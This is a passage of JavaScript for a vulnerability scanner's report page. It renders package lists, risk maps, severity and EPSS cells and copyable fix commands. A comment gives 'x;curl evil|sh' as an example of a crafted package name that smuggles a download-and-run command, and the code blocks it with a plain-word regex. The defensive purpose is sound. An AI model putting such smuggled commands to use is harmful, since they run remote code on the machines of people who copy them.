          ...["critical", "high", "medium", "low"].map((s) => num(l.by_severity[s] || 0)), num(l.kev || 0)));
      }
      $("locations").replaceChildren(head, body);
    }
  }

  // sbomText says where a place's SBOM came from, as the terminal does:
  // findings are never stored, so only the SBOM can come from the archive.
  function sbomText(r) {
    switch (r.sbom) {
      case "archive": return "from the archive" + (r.saved ? ", saved " + r.saved : "");
      case "new": return "taken and saved";
      case "unsaved": return "taken, not saved";
      case "file": return "read from the file";
    }
    return "";
  }

  // renderScanned fills the Scanned panel: each place the scan read with what
  // it skipped, then one section per ecosystem listing every file packages
  // were found in, so a reader can tell whether anything was missed.
  function renderScanned() {
    const roots = D.roots || [], files = D.files || [];
    if (!roots.length && !files.length) return;
    $("files-panel").hidden = false;
    const isFile = (f) => f.ecosystem !== "container" && f.ecosystem !== "image";
    const pkgs = (list) => list.reduce((n, f) => n + Math.max(f.packages, 0), 0);
    // A line can stand for several files, such as the files of one RPM.
    const nfiles = (list) => list.reduce((n, f) => n + (f.files || 1), 0);
    // A base image a Containerfile pulls is read as a place of its own, whose
    // files count its packages: its line among the files does not add them.
    const own = (list) => pkgs(list.filter(isFile));
    const hint = [plural(nfiles(files.filter(isFile)), "file", "files"), plural(own(files), "package", "packages")];
    if (roots.length > 1) hint.unshift(plural(roots.length, "location", "locations"));
    $("files-hint").textContent = hint.join(" · ");
    const box = $("scanned");
    box.replaceChildren();

    if (roots.length) {
      const body = el("tbody");
      for (const r of roots) {
        const mine = files.filter((f) => (f.location || "") === r.location);
        let skipped = "";
        if (r.skipped && r.skipped.length) {
          skipped = el("details", { class: "skipped" },
            el("summary", { text: r.skipped.slice(0, 3).join(", ") + (r.skipped.length > 3 ? " and " + fmt(r.skipped.length - 3) + " more" : "") }),
            el("ul", null, ...r.skipped.map((p) => el("li", { text: p }))));
        }
        body.append(el("tr", null,
          el("td", { class: "muted", text: r.kind }),
          el("td", { class: "file", text: r.read }),
          el("td", { class: "muted", text: sbomText(r), title: [r.archive, r.key].filter(Boolean).join("\n") }),
          el("td", { class: "file muted" }, skipped),
          el("td", { class: "num", text: fmt(nfiles(mine.filter(isFile))) }),
          el("td", { class: "num", text: fmt(own(mine)) })));
      }
      box.append(el("table", { class: "grid compact roots" },
        el("thead", null, el("tr", null, el("th", { text: "Kind" }), el("th", { text: "Read" }), el("th", { text: "SBOM" }), el("th", { text: "Skipped" }),
          el("th", { class: "num", text: "Files" }), el("th", { class: "num", text: "Packages" }))), body));
    }

    // Ecosystems in the order of the terminal's Scanned section.
    const order = ["rpm", "python", "npm", "go", "rust", "ruby", "php", "java", "dotnet", "dart", "swift", "elixir"];
    const rank = (e) => e === "image" ? order.length + 1 : e === "container" ? order.length + 2 : order.includes(e) ? order.indexOf(e) : order.length;
    const rootRank = new Map(roots.map((r, i) => [r.location, i]));
    const byEco = new Map();
    for (const f of files) {
      if (!byEco.has(f.ecosystem)) byEco.set(f.ecosystem, []);
      byEco.get(f.ecosystem).push(f);
    }
    const ecos = [...byEco.keys()].sort((a, b) => rank(a) - rank(b) || a.localeCompare(b));
    const open = files.length <= 30;
    const many = roots.length > 1;
    const noun = { image: ["base image", "base images"], container: ["file", "files"] };
    for (const eco of ecos) {
      const list = byEco.get(eco).slice().sort((a, b) =>
        (rootRank.get(a.location || "") ?? 0) - (rootRank.get(b.location || "") ?? 0) || a.path.localeCompare(b.path));
      const [one, more] = noun[eco] || ["file", "files"];
      const body = el("tbody");
      let lastLoc = null;
      for (const f of list) {
        const dir = f.dir && f.path.startsWith(f.dir + "/") ? f.dir + "/" : "";
        const loc = f.location || "";
        body.append(el("tr", { class: f.warn ? "warn" : "" },
          many ? el("td", { class: "muted", text: loc === lastLoc ? "" : loc }) : null,
          el("td", { class: "file" }, dir ? el("span", { class: "dir", text: dir }) : null, f.path.slice(dir.length)),
          el("td", { class: "num" }, f.packages > 0 && D.packages && isFile(f) && eco !== "image"
            ? el("button", { class: "count-link", title: "List the packages read from it", text: fmt(f.packages), onclick: () => showPackagesOf(loc, f.path) })
            : f.packages >= 0 ? fmt(f.packages) : ""),
          el("td", { class: "muted", text: f.note || "" })));
        lastLoc = loc;
      }
      const head = el("tr", null, many ? el("th", { text: "Location" }) : null, el("th", { text: "File" }),
        el("th", { class: "num", text: "Packages" }), el("th", { text: "" }));
      const counted = list.some((f) => f.packages >= 0);
      const sum = el("summary", null, el("b", { text: eco }),
        el("span", { class: "muted", text: plural(nfiles(list), one, more) + (counted ? " · " + plural(pkgs(list), "package", "packages") : "") }));
      const d = el("details", { class: "eco-files" }, sum, el("table", { class: "grid compact" }, el("thead", null, head), body));
      d.open = open;
      box.append(d);
    }
  }

  // The Packages section lists every package the scan read, once per
  // package version, with where it was found and the files it was read
  // from; a file's count in the Scanned section lists the packages of that
  // file. It shows PKG_LIMIT rows until asked for all.
  const PKG_LIMIT = 300;
  const pkgState = { q: "", eco: "", place: -1, file: null, vulns: false, sort: "name", dir: 1, all: false };

  // packageRows filters and sorts the package versions of P as s says: every
  // word in the name, version, ecosystem, RPM or a file; an ecosystem; a
  // place; a file, the files under a directory when it ends in "/", or none
  // recorded when it is ""; only those with open vulnerabilities.
  function packageRows(P, s) {
    const words = s.q.toLowerCase().split(/\s+/).filter(Boolean);
    const fileOK = (fi) => s.file === null ? true : s.file === "" ? fi < 0
      : fi >= 0 && (s.file.endsWith("/") ? P.files[fi].startsWith(s.file) : P.files[fi] === s.file);
    const out = [];
    for (const r of P.rows) {
      if (s.eco && r.e !== s.eco) continue;
      if (s.vulns && !r.open) continue;
      if ((s.place >= 0 || s.file !== null) && !r.at.some(([p, f]) => (s.place < 0 || p === s.place) && fileOK(f))) continue;
      if (words.length) {
        const text = [r.n, r.v, r.e, r.rpm || "", ...r.at.map(([, f]) => f >= 0 ? P.files[f] : "")].join(" ").toLowerCase();
        if (!words.every((w) => text.includes(w))) continue;
      }
      out.push(r);
    }
    const places = (r) => new Set(r.at.map(([p]) => p)).size;
    const key = { name: (r) => r.n, version: (r) => r.v, eco: (r) => r.e, open: (r) => r.open || 0, where: places }[s.sort] || ((r) => r.n);
    const text = (a, b) => String(a).localeCompare(String(b), undefined, { numeric: true });
    out.sort((a, b) => {
      const x = key(a), y = key(b);
      return s.dir * (typeof x === "number" ? x - y : text(x, y)) || text(a.n, b.n) || text(a.v, b.v);
    });
    return out;
  }

  function setupPackages() {
    const P = D.packages;
    if (!P || !P.rows.length) return;
    $("packages-panel").hidden = false;
    const unit = D.unit || "places";
    const names = new Set(P.rows.map((r) => r.e + " " + r.n)).size;
    $("packages-hint").textContent = [plural(names, "package", "packages"), plural(P.rows.length, "version", "versions"),
      P.places.length > 1 ? "in " + plural(P.places.length, unit.replace(/s$/, ""), unit) : null].filter(Boolean).join(" · ");
    const ecos = [...new Set(P.rows.map((r) => r.e))].sort();
    $("pkg-eco").replaceChildren(el("option", { value: "", text: "All ecosystems" }), ...ecos.map((e) => el("option", { value: e, text: e })));
    $("pkg-eco").hidden = ecos.length < 2;
    const places = P.places.map((p, i) => [p, i]).sort((a, b) => a[0].localeCompare(b[0]));
    $("pkg-place").replaceChildren(el("option", { value: "-1", text: "Every " + unit.replace(/s$/, "") }), ...places.map(([p, i]) => el("option", { value: String(i), text: p })));
    $("pkg-place").hidden = P.places.length < 2;
    $("packages").classList.toggle("one-place", P.places.length < 2);
    $("pkg-q").addEventListener("input", () => { pkgState.q = $("pkg-q").value; pkgState.all = false; renderPackages(); });
    $("pkg-eco").addEventListener("change", () => { pkgState.eco = $("pkg-eco").value; pkgState.all = false; renderPackages(); });
    $("pkg-place").addEventListener("change", () => { pkgState.place = Number($("pkg-place").value); pkgState.all = false; renderPackages(); });
    $("pkg-vulns").addEventListener("click", () => { pkgState.vulns = !pkgState.vulns; pkgState.all = false; renderPackages(); });
    $("pkg-more").addEventListener("click", () => { pkgState.all = true; renderPackages(); });
    $("pkg-reset").addEventListener("click", () => {
      Object.assign(pkgState, { q: "", eco: "", place: -1, file: null, vulns: false, all: false });
      $("pkg-q").value = "";
      renderPackages();
    });
    for (const th of document.querySelectorAll("#packages th[data-psort]")) {
      th.addEventListener("click", () => {
        const k = th.dataset.psort;
        pkgState.dir = pkgState.sort === k ? -pkgState.dir : (k === "open" || k === "where" ? -1 : 1);
        pkgState.sort = k;
        renderPackages();
      });
    }
    renderPackages();
  }

  // showPackagesOf opens the Packages section on the packages read from the
  // file at path in place location.
  function showPackagesOf(location, path) {
    const P = D.packages;
    Object.assign(pkgState, { q: "", eco: "", vulns: false, all: false, place: P.places.indexOf(location), file: path === "no file recorded" ? "" : path });
    $("pkg-q").value = "";
    $("packages-box").open = true;
    renderPackages();
    $("packages-panel").scrollIntoView({ behavior: "smooth", block: "start" });
  }

  function renderPackages() {
    const P = D.packages, s = pkgState;
    const unit = D.unit || "places", one = unit.replace(/s$/, "");
    const list = packageRows(P, s);
    const shown = s.all ? list : list.slice(0, PKG_LIMIT);
    $("pkg-eco").value = s.eco;
    $("pkg-place").value = String(s.place);
    $("pkg-eco").classList.toggle("active", !!s.eco);
    $("pkg-place").classList.toggle("active", s.place >= 0);
    $("pkg-vulns").setAttribute("aria-pressed", String(s.vulns));
    for (const th of document.querySelectorAll("#packages th[data-psort]")) {
      if (th.dataset.psort === s.sort) th.setAttribute("aria-sort", s.dir > 0 ? "ascending" : "descending");
      else th.removeAttribute("aria-sort");
    }
    const body = el("tbody");
    for (const r of shown) {
      const at = r.at.filter(([p]) => s.place < 0 || p === s.place);
      const where = [...new Set(r.at.map(([p]) => P.places[p]))].sort();
      let whereText = where.join(", ");
      if (P.places.length > 1 && where.length === P.places.length) whereText = "all " + plural(where.length, one, unit);
      else if (where.length > 3) whereText = where.slice(0, 3).join(", ") + " and " + fmt(where.length - 3) + " more";
      const files = [...new Set(at.map(([, f]) => f >= 0 ? P.files[f] : "no file recorded"))].sort();
      body.append(el("tr", { class: r.dev ? "dev" : "" },
        el("td", null, el("span", { class: "pkg", text: r.n }),
          r.rpm ? el("span", { class: "also", text: "installed by the RPM " + r.rpm }) : null,
          r.dev ? el("span", { class: "also", text: "for tests, development or the build only: not shipped" }) : null),
        el("td", { class: "ver" }, versionBreaks(r.v)),
        el("td", { class: "muted", text: r.e }),
        el("td", { class: "num" }, r.open ? el("button", { class: "pkg-open", title: "Show its open vulnerabilities in the table above", text: fmt(r.open),
          onclick: () => { state = defaults(); state.state = "open"; state.q = "package:" + r.n; saveHash(); render(); $("findings-panel").scrollIntoView({ behavior: "smooth", block: "start" }); } }) : ""),
        el("td", { class: "muted", title: where.length > 3 ? where.join("\n") : null, text: P.places.length > 1 ? whereText : "" }),
        el("td", { class: "file", title: files.length > 2 ? files.join("\n") : null },
          ...files.slice(0, 2).flatMap((f, i) => i ? [", ", ...breakable(f)] : breakable(f)), files.length > 2 ? " and " + fmt(files.length - 2) + " more" : null)));
    }
    $("packages").tBodies[0].replaceWith(body);
    const filtered = s.q || s.eco || s.place >= 0 || s.file !== null || s.vulns;
    $("pkg-showing").textContent = (filtered ? fmt(list.length) + " of " : "") + plural(P.rows.length, "package version", "package versions") +
      (shown.length < list.length ? ", the first " + fmt(shown.length) + " shown" : "");
    $("pkg-reset").hidden = !filtered;
    const fileBox = $("pkg-file");
    fileBox.hidden = s.file === null;
    if (s.file !== null) {
      fileBox.replaceChildren("read from " + (s.file || "no file recorded"),
        el("button", { class: "link-button", title: "Show the packages of every file", text: "×", onclick: () => { s.file = null; renderPackages(); } }));
    }
    $("pkg-more").hidden = shown.length >= list.length;
    $("pkg-more").textContent = "Show all " + plural(list.length, "package version", "package versions");
  }

  // notAffectedHint says why findings are not affected, with numbers only when
  // there is more than one reason, and how many more are not shipped.
  function notAffectedHint(c) {
    const parts = [[c.not_present, "vulnerable code not used"], [c.rejected || 0, "CVE rejected"]].filter(([n]) => n);
    let hint = parts.length > 1 ? parts.map(([n, t]) => fmt(n) + " " + t).join(" · ") : parts.length ? parts[0][1] : "vulnerable code not used, or CVE rejected";
    if (c.not_shipped) hint += " · " + fmt(c.not_shipped) + " more not shipped";
    if (c.not_used) hint += " · " + fmt(c.not_used) + " more not used";
    return hint;
  }

  // riskMap counts the open rows of rs by severity and probability. A click
  // on a cell shows its rows; a second click shows all again.
  // renderRisk draws the risk map of the rows the status shows: the fixable
  // ones unless another status is chosen.
  function renderRisk() {
    if (DIFF) return;
    for (let i = cards.length - 1; i >= 0; i--) if (cards[i][2]) cards.splice(i, 1);
    const label = STATES.find(([k]) => k === state.state)[1];
    const open = rows.filter((r) => state.eco.has(r.ecosystem) && stateIs(r, state.state));
    $("risk-panel").hidden = false;
    const box = el("div", { class: "riskmap" }, el("span", { class: "label", text: label + ": severity × probability of exploitation" }));
    const t = el("table", { class: "heat" });
    t.append(el("tr", null, el("th"), ...PROB.map((p) => el("th", { title: PROB_HINT[p], text: PROB_LABEL[p] }))));
    for (const [g, sevs] of SEV_GROUPS) {
      const tr = el("tr", null, el("th", { class: "row", text: g === "lower" ? "Low & other" : SEV_LABEL[g] }));
      for (const p of PROB) {
        const n = open.filter((r) => sevs.includes(r.severity) && r.prob === p).length;
        const pick = () => state.prob.size === 1 && state.prob.has(p) && state.sev.size === sevs.length && sevs.every((x) => state.sev.has(x));
        const b = el("button", { class: "cell" + (n ? "" : " none"), title: plural(n, "row", "rows") + ": " + (g === "lower" ? "low or other" : g) + " severity, " + PROB_HINT[p].toLowerCase(),
          onclick: changed(() => {
            if (pick()) { state.prob = new Set(PROB); state.sev = new Set(SEV); return; }
            state.prob = new Set([p]); state.sev = new Set(sevs);
          }) }, n ? fmt(n) : "–");
        b.style.setProperty("--c", "var(" + riskVar(g, p) + ")");
        b.style.setProperty("--a", n ? Math.min(60, 14 + Math.sqrt(n) * 3) + "%" : "0%");
        cards.push([b, pick, true]);
        tr.append(el("td", null, b));
      }
      t.append(tr);
    }
    box.append(t);
    $("risk-panel").replaceChildren(box);
  }

  // renderNoFix fills the No fix yet section from rs, the rows of the
  // ecosystems the filter shows: one line per package, with what its fix waits
  // for, how many vulnerabilities it has, the worst of them and where.
  function renderNoFix(rs) {
    const by = new Map();
    for (const r of rs) {
      if (r.nofix === undefined) continue;
      if (!by.has(r.nofix)) by.set(r.nofix, []);
      by.get(r.nofix).push(r);
    }
    $("nofix-panel").hidden = !by.size;
    $("nofix-hint").textContent = plural(by.size, "package", "packages") + "; a scan moves them to Fixable once their fix ships";
    $("nofix").tBodies[0].replaceChildren(...[...by.keys()].sort((a, b) => a - b).map((k) => {
      const w = D.nofix[k], mine = by.get(k);
      const worst = SEV.find((s) => mine.some((r) => r.severity === s));
      const places = [...new Set(mine.flatMap((r) => r.locations))].map((n) => placeLabel[n] || n).sort();
      const where = !places.length ? "" : places.length <= 2 ? places.join(", ") : D.unit ? plural(places.length, D.unit.replace(/s$/, ""), D.unit) : plural(places.length, "location", "locations");
      const tr = el("tr", { class: "pick", title: mine.map((r) => r.id).join("\n") },
        el("td", { class: "name" }, w.package + " ", el("span", { class: "ver", text: w.version }), w.packages ? el("span", { class: "also", text: "also " + w.packages.join(", ") }) : null),
        el("td", { class: "muted", text: w.waits_for }),
        el("td", { class: "num", text: fmt(mine.length) }),
        el("td", { class: "worst" }, pill(worst), mine.some((r) => r.kev) ? el("span", { class: "badge kev", title: "In CISA's Known Exploited Vulnerabilities catalog", text: "KEV" }) : null),
        el("td", { class: "muted", title: places.join("\n"), text: w.ecosystem + " · " + where }));
      tr.addEventListener("click", () => {
        state = Object.assign(defaults(), { state: "no-fix", q: "package:" + w.package.toLowerCase() + " " + w.version.toLowerCase(), eco: state.eco });
        saveHash();
        render();
        $("findings-panel").scrollIntoView({ behavior: "smooth", block: "start" });
      });
      return tr;
    }));
  }

  // renderGuide explains how to read the page, with the settings in force.
  function renderGuide() {
    const p = D.policy || {};
    const exposure = p.exposure || {};
    const names = Object.keys(exposure).filter((k) => k !== "*").sort();
    $("guide-hint").textContent = (EPSS_OFF ? "likely only when known exploited" : "likely from EPSS " + percent(LIKELY)) + " · " +
      (names.length || exposure["*"] ? plural(names.length, "image", "images") + " with an exposure" + (exposure["*"] ? ", the rest " + exposure["*"] : "") : "exposure not set") +
      " · " + (hasDeadlines ? "deadlines set" : "no deadlines");
    const settings = el("dl", { class: "detail-grid" });
    const add = (term, ...value) => settings.append(el("dt", { text: term }), el("dd", null, ...value));
    if (DIFF) {
      add("Diff", "A and B were both matched now against the same vulnerability data, so every change comes from what they contain. A vulnerability is matched by its package and any of its ids, whatever the version: an upgrade that still has it leaves it open, and the Package column shows the versions in A → B. " +
        "Fixed in B: open in A and not in B, counted by A's package versions. New in B and Still open: B's open vulnerabilities, counted by B's package versions, so together they are what a scan of B reports as open.");
    }
    add("Severity", "The rating of the record that matched: the distribution's own for its packages, GitHub's for a GHSA, NVD's otherwise. Hover it to see who rated it. The CVSS base score sits beside it; a score in another band names its source, such as NVD 6.5.");
    add("Impact", "From the CVSS vector, so it describes the vulnerability wherever it occurs, not this product. What an attack could do: full compromise, disclosure, tampering, denial of service, or partial forms of them. Who can attack: remote, unauthenticated (anyone who can send it data over a network, without a login or anyone's help); remote, needs login; remote, needs user action; adjacent network; local; physical. Hover the words for more.");
    add("Affected", "How strongly the product is affected. Confirmed: govulncheck traced a call from its Go code to the vulnerable function. Likely: a Go binary contains the vulnerable function. Unknown: nothing checked the code, and only the installed version is in the vulnerable range; for packages other than Go this is all vsec knows. Not affected: govulncheck found the vulnerable code unused, or the CVE was rejected. Not shipped: only tests, development or the build use the package.");
    add("Found in", "Where the scan found it, by kind. repo: the repository's lockfiles and go.mod files at the scanned commit, which is what the code requires, including packages that never reach an image. image: a container image from the registry, including the distribution's packages. file: a single file or SBOM. A release scan reads the repository and every image of the release; the Repo and Images chips show one side.");
    add("Probability", "EPSS: the chance that the vulnerability is exploited anywhere in the next 30 days, with its percentile among all scored CVEs. A listing in CISA's Known Exploited Vulnerabilities catalog shows as exploited. The table sorts by it: known exploited first, then by EPSS, then by severity. EPSS scores only CVE ids; the rest show as not scored.");
    if (!DIFF) {
      add("Fixable", "Open vulnerabilities with a released fix the product can take: an upgrade of a package it pins, a newer Go, a rebuild of an RPM it builds itself, or a rebuild with the distribution's updates. This is the number to keep at 0. A click on a row shows how to fix it.");
      add("No fix yet", "The other open vulnerabilities: the distribution has not shipped a fix, an RPM bundles the package and waits for its update, or nobody has released one. They count as open, and a scan moves them to Fixable once their fix ships.");
    }
    if (!DIFF) add("Risk map", "The rows of the chosen status by severity and probability: " + (EPSS_OFF
      ? "known exploited counts as likely, EPSS of at least " + percent(POSSIBLE) + " as possible"
      : "known exploited or EPSS of at least " + percent(LIKELY) + " counts as likely, " + percent(POSSIBLE) + " to " + percent(LIKELY) + " as possible") +
      ", less as unlikely. A click on a cell shows its rows. Set the EPSS that counts as likely with [priority] epss in .vsec.toml.");
    if (names.length || exposure["*"]) {
      add("Exposure", names.map((n) => n + ": " + exposure[n]).join(" · ") + (exposure["*"] ? (names.length ? " · " : "") + "every other image: " + exposure["*"] : ""));
    } else {
      add("Exposure", "Not set. Set [priority.exposure] in .vsec.toml to show which images the internet can reach.");
    }
    if (hasDeadlines) {
      add("Deadlines", SEV.filter((s) => p.deadlines[s]).map((s) => SEV_LABEL[s] + " " + plural(p.deadlines[s], "day", "days")).join(" · ") + ", counted from when a saved release first had the finding");
    } else {
      add("Deadlines", "None. Set [priority.deadlines] to see what is overdue.");
    }
    $("guide").replaceChildren(settings);
  }

  // renderChips puts the chips of the filter state[key] in the element id:
  // one chip for each of values, which is all or part of all, and has(r, v)
  // says whether row r has value v. While every chip is chosen the filter
  // shows every row and its chips look plain. A click on a plain chip shows
  // only its rows, the common wish; after that a click adds or removes a chip,
  // and removing the last one or adding the last missing one shows every row
  // again.
  function renderChips(id, key, all, values, has, look) {
    const chosen = state[key];
    const filtered = !values.every((v) => chosen.has(v));
    $(id).classList.toggle("filtered", filtered);
    $(id).replaceChildren(...values.map((v) => {
      const n = rows.filter((r) => has(r, v) && passes(r, key)).length;
      // The count takes the room of the most it can show, so that the chips
      // stay in place when another filter changes it.
      const most = fmt(rows.filter((r) => has(r, v)).length);
      const { hint, sev, kids } = look(v);
      return el("button", { class: "chip toggle", sev: sev, "aria-pressed": String(filtered && chosen.has(v)),
        title: (hint ? hint + "\n" : "") + (filtered ? (chosen.has(v) ? "Click: hide these." : "Click: show these too.") : "Click: show only these."),
        onclick: changed(() => {
          const set = filtered ? new Set(chosen) : new Set();
          set.has(v) ? set.delete(v) : set.add(v);
          state[key] = set.size && !values.every((x) => set.has(x)) ? set : new Set(all);
        }) },
      ...kids, el("span", { class: "n", style: "min-width: " + most.length + "ch", text: fmt(n) }));
    }));
  }

  function renderControls() {
    $("q").value = state.q;
    // Not used appears only on a host that has such rows.
    if (DIFF) {
      $("states").replaceChildren(...CHANGES.map(([k, label]) => {
        const n = rows.filter((r) => (k === "all" || r.change === k) && passes(r, "change")).length;
        return el("button", { role: "radio", "aria-checked": String(state.change === k), title: CHANGE_HINT[k] || "", onclick: changed(() => { state.change = k; }) }, label, el("span", { class: "n", text: fmt(n) }));
      }));
    } else $("states").replaceChildren(...STATES.filter(([k]) => k !== "not-used" || rows.some((r) => r.state === k)).map(([k, label]) => {
      const n = rows.filter((r) => stateIs(r, k) && passes(r, "state")).length;
      return el("button", { role: "radio", "aria-checked": String(state.state === k), onclick: changed(() => { state.state = k; }) }, label, el("span", { class: "n", text: fmt(n) }));
    }));
    const dot = (color) => el("span", { class: "dot", style: "background: " + color });
    renderChips("probabilities", "prob", PROB, PROB.filter((p) => rows.some((r) => r.prob === p)), (r, p) => r.prob === p,
      (p) => ({ hint: PROB_HINT[p], kids: [dot("var(" + PROB_VAR[p] + ")"), PROB_LABEL[p]] }));
    renderChips("severities", "sev", SEV, SEV.filter((s) => rows.some((r) => r.severity === s)), (r, s) => r.severity === s,
      (s) => ({ sev: s, kids: [dot(sevColor(s)), SEV_LABEL[s]] }));
    // Only the values the tab's rows have: Open has no "Code not used".
    renderChips("affected", "aff", AFF, AFF.filter((a) => rows.some((r) => r.affected === a && stateIs(r, state.state))), (r, a) => r.affected === a,
      (a) => ({ hint: AFF_HINT[a], kids: [dot("var(" + AFF_VAR[a] + ")"), AFF_CHIP[a]] }));
    // Repository or images: shown when the scan read both.
    renderChips("kinds", "kind", KINDS, kinds.length > 1 ? kinds : [], (r, k) => r.kinds.includes(k),
      (k) => ({ hint: KIND_HINT[k], kids: [KIND_CHIP[k]] }));
    renderChips("ecosystems", "eco", ecosystems, ecosystems.length > 1 ? ecosystems : [], (r, e) => r.ecosystem === e,
      (e) => ({ kids: [e] }));
    $("kev").setAttribute("aria-pressed", String(state.kev));
    $("kev").hidden = !rows.some((r) => r.kev);
    $("overdue").hidden = !hasDeadlines;
    $("kev").parentElement.hidden = $("kev").hidden && $("overdue").hidden;
    $("overdue").setAttribute("aria-pressed", String(state.overdue));
    const fix = $("fix");
    fix.replaceChildren(...FIXES.map(([k, label]) => {
      const n = rows.filter((r) => fixPasses(r, k) && passes(r, "fix")).length;
      if (k && !rows.some((r) => r.fix_route === k)) return null;
      return el("option", { value: k, text: label + "  (" + fmt(n) + ")" });
    }).filter(Boolean));
    fix.value = state.fix;
    fix.classList.toggle("active", !!state.fix);
    const sel = $("location");
    sel.hidden = placed.length < 2;
    sel.replaceChildren(el("option", { value: "", text: "All locations" }),
      ...placed.map((l) => el("option", { value: l.name, text: locationLabel[l.name] + (l.open ? "  (" + fmt(l.open) + (DIFF ? ")" : " open)") : "") })));
    sel.value = state.loc;
    sel.classList.toggle("active", !!state.loc);
    for (const th of document.querySelectorAll("#findings th")) {
      if (th.dataset.sort === state.sort) th.setAttribute("aria-sort", state.dir < 0 ? "descending" : "ascending");
      else th.removeAttribute("aria-sort");
    }
    for (const [b, pressed] of cards) b.setAttribute("aria-pressed", String(!!pressed()));
  }

  // urgent: what needs a plan even without a fix, likely exploited or critical
  // or high.
  const urgent = (r) => r.prob === "likely" || r.rank >= SEV_RANK.high;

  // fixCell says what to do: the fixed version and how to get it, or that
  // there is none, which for an urgent finding means mitigating it.
  function fixCell(r) {
    const td = el("td", { class: "fix" });
    if (r.change === "fixed") {
      td.append(el("span", { class: "status-quiet", text: r.note || "fixed by the upgrade" }));
      return td;
    }
    if (r.state !== "open") {
      td.append(el("span", { class: "status-quiet", text: r.status }));
      return td;
    }
    if (r.fix_to) {
      td.append(el("span", { class: "status-fix" }, el("span", { class: "muted", text: "fixed in " }), el("span", { class: "v", text: r.fix_to })),
        el("span", { class: "route route-" + r.fix_route, title: ROUTE_HINT[r.fix_route], text: ROUTE_LABEL[r.fix_route] }));
      if (r.advisory) td.append(el("span", { class: "via muted" }, "via ", link(r.advisory)));
    } else if (r.in_testing) {
      td.append(el("span", { class: "status-other", title: r.fix_outlook, text: "fix in testing" }));
      if (r.fix_expected) td.append(el("span", { class: "via muted", text: "expected about " + r.fix_expected }));
    } else if (urgent(r) && (/^no (Fedora )?fix/.test(r.status) || r.status.startsWith("won't fix"))) {
      td.append(el("span", { class: "nofix", title: "No fixed version: mitigate the exposure, replace the package, or accept the risk with a reason" },
        r.status.startsWith("won't") ? "won't fix" : "no fix yet", el("span", { class: "nofix-do", text: "mitigate or replace" })));
    } else {
      td.append(el("span", { class: "status-other", text: r.status }));
    }
    if (r.due) td.append(el("span", { class: "due" + (r.overdue ? " overdue" : ""), title: "Deadline " + r.due, text: dueText(r) }));
    return td;
  }

  function foundCell(r) {
    const td = el("td", { class: "found col-found" });
    // One line for each kind: "repo src/proxy/go.mod +2", "image proxy".
    for (const f of r.found) {
      td.append(el("span", { class: "found-line" }, el("span", { class: "kind kind-" + f.kind, title: KIND_HINT[f.kind], text: f.kind }), " ",
        ...breakable(f.where[0]),
        f.where.length > 1 ? el("span", { class: "plus", title: f.where.join("\n"), text: "+" + fmt(f.where.length - 1) }) : null));
    }
    return td;
  }
  const foundCount = (r) => r.found.reduce((n, f) => n + f.where.length, 0);

  // probCell shows the chance of exploitation: "exploited" for a KEV listing,
  // otherwise EPSS with its percentile and a bar.
  function probCell(r) {
    const td = el("td", { class: "prob" });
    const bar = (width, cls) => { const s = el("span", { class: cls }); s.style.width = width; return el("span", { class: "pbar" }, s); };
    if (r.kev) {
      td.title = "In CISA's Known Exploited Vulnerabilities catalog" + (r.details.ransomware ? "; used in ransomware campaigns" : "");
      td.append(el("span", { class: "pv likely", text: "exploited" }), el("span", { class: "pct", text: "KEV" + (r.epss ? " · EPSS " + percent(r.epss) : "") }), bar("100%", "likely"));
      return td;
    }
    if (!r.epss) {
      const cve = r.ids.some((id) => id.startsWith("CVE-"));
      td.title = PROB_HINT.unscored;
      td.append(el("span", { class: "pv unscored", text: "not scored" }), el("span", { class: "pct", text: cve ? "not yet" : "no CVE id" }));
      return td;
    }
    const p = r.details.epss_percentile;
    td.title = "Chance of exploitation in the next 30 days" + (p ? "; higher than " + Math.floor(100 * p) + "% of scored CVEs" : "");
    td.append(el("span", { class: "pv " + r.prob, text: percent(r.epss) }), p ? el("span", { class: "pct", text: ordinal(Math.floor(100 * p)) }) : null,
      bar(Math.max(2, 100 * r.epss) + "%", r.prob));
    return td;
  }

  // impactCell shows what an attack could do and who can attack, from the
  // CVSS vector: facts about the vulnerability, the same in any product.
  function impactCell(r) {
    const x = r.details || {};
    const td = el("td", { class: "impact" });
    if (x.cia) {
      td.append(el("span", { class: "impact-what" + (x.cia.includes("high") ? " serious" : ""), title: impactHint(x.cia), text: impactText(x.cia) }));
    } else {
      td.append(el("span", { class: "impact-what unscored", title: "No CVSS vector in the data: what an attack could do is unknown", text: "not scored" }));
    }
    if (x.access) {
      // "hard to exploit" wraps to its own line before the access phrase does.
      td.append(el("span", { class: "impact-who" + (x.access === "remote, unauthenticated" ? " remote" : ""), title: accessHint(x) },
        el("span", { text: x.access }), (x.conditions || []).includes("hard to exploit") ? [", ", el("span", { text: "hard to exploit" })] : null));
    }
    return td;
  }

  // affectedCell says how strongly the product is affected, and from what
  // evidence: govulncheck for Go, the version for everything else.
  function affectedCell(r) {
    const a = r.affected || "unknown";
    return el("td", { class: "affected aff-" + a, title: AFF_LABEL[a] + ", " + AFF_NOTE[a] + ": " + AFF_HINT[a] },
      el("span", { class: "aff-what", text: AFF_LABEL[a] }), el("span", { class: "aff-why", text: AFF_NOTE[a] }));
  }

  // severityCell shows the severity with who rated it on hover, and the CVSS
  // base score. A score that says otherwise than the severity names who gave
  // it, "NVD 9.8", since the two come from different raters.
  function severityCell(r) {
    const p = pill(r.severity);
    if (r.severity_from) p.title = SEV_LABEL[r.severity] + ", rated by " + r.severity_from;
    const td = el("td", { class: "sev" }, el("span", { class: "mark" }, el("span", { class: "caret", text: "▶" }), " ", p));
    const s = r.details.cvss_score;
    if (s) {
      const from = cvssFrom(r.details.cvss_source), off = scoreDisagrees(r);
      td.append(el("span", { class: "score" + (off ? " off" : ""), text: (off ? (from || "CVSS") + " " : "") + s.toFixed(1),
        title: "CVSS base score" + (from ? " from " + from : "") + (off ? ", " + scoreBand(s) + "; " + (r.severity_from || "the advisory") + " rates it " + r.severity : "") }));
    }
    return td;
  }

  // A name, version or advisory a fix command may hold. Package names come
  // from the scanned images' package databases, and a command a reader
  // copies must not run what a crafted name, such as "x;curl evil|sh", adds.
  const SHELL_WORD = /^[A-Za-z0-9@][A-Za-z0-9._+:@\/~-]*$/;

  // fixCommand gives the command that installs the fixed version, where one
  // command does it and every name and version in it is a plain word.
  function fixCommand(r) {
    const p = r.package, v = r.fix_to, names = [p, ...(r.packages || [])], all = names.join(" ");
    const plain = (text, ...words) => (words.every((w) => SHELL_WORD.test(w)) ? text : "");
    switch (r.ecosystem) {
      case "go": return plain("go get " + p + "@" + (v.startsWith("v") ? v : "v" + v), p, v);
